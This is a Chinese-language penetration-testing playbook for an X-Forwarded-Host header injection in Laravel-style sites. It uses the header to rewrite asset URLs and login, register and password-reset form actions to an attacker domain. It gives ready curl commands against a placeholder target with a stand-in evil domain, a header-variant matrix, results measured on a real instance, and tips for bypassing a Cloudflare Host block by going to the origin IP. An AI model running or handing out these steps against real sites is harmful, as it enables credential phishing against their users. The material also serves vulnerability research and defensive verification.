# X-Forwarded-Host 未校验 → 认证页全部绝对 URL 与 <form action> 被任意域劫持

## 原理
应用（Laravel `url()` / `asset()` / `route()` 在请求上下文里生成绝对 URL）直接从 `X-Forwarded-Host` 派生站点根，且未做 Host 白名单校验。带该头访问时：

- 页面里 favicon / CSS / JS / logo **以及 `<form action>`** 全部改成攻击者域；
- 用户在「看起来仍是官方域名」的页面上提交账号密码，POST 目标被改成攻击者域 → 凭据钓鱼；
- 直接改 `Host:` 会被边缘（Cloudflare）403 拦，但 `X-Forwarded-Host` 可正常穿透到应用 —— 这是本手法的主要价值。

## 适用条件
- 目标为 SSR 模板站点（Laravel / CI / Rails 类），页面内出现大量绝对 URL；
- 前置 CDN/反代会把 `X-Forwarded-Host` 原样透传到应用（Cloudflare + 源站直连两点都试）；
- **无需认证**，登录/注册/忘记密码/重置页全都在射程内；
- 验证必须用保留域（`*.example.com`），不要指向真实第三方。

## 复现（四步定论）
```bash
H='https://<target>'
EV='evil-zzq.example.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 基线：页面上不应出现 EV
curl -sS -k --noproxy '*' -A "$UA" "$H/forgot-password" -o base.html -w 'base %{http_code} %{size_download}\n'
grep -c "$EV" base.html        # 期望 0

# ② 主判据：只加 X-Forwarded-Host（不改 Host）
curl -sS -k --noproxy '*' -A "$UA" -H "X-Forwarded-Host: $EV" \
     "$H/forgot-password" -o xfh.html -w 'xfh %{http_code} %{size_download}\n'
grep -c "$EV" xfh.html
grep -oE '<form action="[^"]*"|<link rel="stylesheet" href="[^"]*"' xfh.html | head

# ③ 同机制在其它认证入口复验（数量只作旁证，关键是 form action）
for p in /login /register /reset-password/zzqFAKEtoken123; do
  curl -sS -k --noproxy '*' -A "$UA" -H "X-Forwarded-Host: $EV" "$H$p" -o o.html -w "$p %{http_code} %{size_download} "
  echo "hits=$(grep -c "$EV" o.html)"
done

# ④ 变异矩阵：证明是 XFH 单一向量
#   X-Forwarded-Host: $EV        → 生效
#   X-Forwarded-Host: $EV:443    → 生效（带端口同样被采信）
#   Forwarded: host=$EV;proto=https → 不生效
#   X-Original-Host / X-Forwarded-Server / X-Host / X-Forwarded-Proto → 不生效
#   Host: $EV                    → Cloudflare 403 / ~553B（前置层拦，非应用行为）
```

## 判据
1. 基线命中 0；加 `X-Forwarded-Host` 后**同一路径同 UA 同出口**命中 15~24 处；
2. 原文必须含被改写的 `<form action="https://<EV>/...">`（不只是静态资源），这是「凭据会被提交到攻击者域」的硬证据；
3. 基线里的官方域在 XFH 响应里**完全消失**（域集合被整体替换）；
4. `Forwarded` / `X-Original-Host` / `X-Forwarded-Server` / `X-Host` 全部无效 → 排除「通用代理行为」；
5. 改 `Host` 被 403 → 说明漏洞在应用回源段而非边缘。

本实例实测矩阵：
| 入口 | 基线 | +XFH |
|---|---|---|
| /forgot-password | 8129B / 0 命中 | 8193B / **16 处**（含 `<form action="https://EV/forgot-password">`） |
| /login | 20565B / 0 | 20661B / 24 处 |
| /register | 22846B / 0 | 22938B / 23 处 |
| /reset-password/<token> | 8644B / 0 | 8704B / 15 处 |

## 影响边界（必须诚实标注）
- **已证实**：认证相关页面的全部绝对 URL 与表单 action 可被任意域劫持 → 同源外观的凭据钓鱼/资源劫持。
- **未证实**：重置邮件里的链接是否随之指向攻击者域。Laravel 的 `ResetPassword` 通知默认用 `config('app.url')` 而非请求 Host，故不能凭页面现象推断邮件链接被劫持；需邮件侧证据（受控收件箱收到带 EV 的链接）才能定论。本实例因发信 500（mail transport 异常被自定义 500 页吞掉）未能证实。
- **302 的 Location 不受影响**：`POST /forgot-password` 与 `POST /reset-password` 的 Location 始终是官方域 —— 不要拿 Location 当判据，判据在页面正文。

## 失败原因速查
| 现象 | 原因 |
|---|---|
| 加 XFH 后命中 0 | 应用用 `config('app.url')`/硬编码域名而非请求 Host；或 CDN 覆写了该头 |
| 只有 `Host:` 生效、XFH 无效 | 反向代理重写了 XFH（常见于 nginx `proxy_set_header X-Forwarded-Host $host`），此时改测 Host 或 `X-Forwarded-Proto` 组合 |
| 一改 Host 就 403 | 边缘按 Host 白名单拦；改用 XFH 从 80/源站 IP `--resolve` 试 |
| 页面被 CDN 缓存 | 加随机 query，检查 `cf-cache-status`，必要时 `Cache-Control: no-cache` |
| 000 / TLS EOF | 走了本地/平台代理，加 `--noproxy '*'` |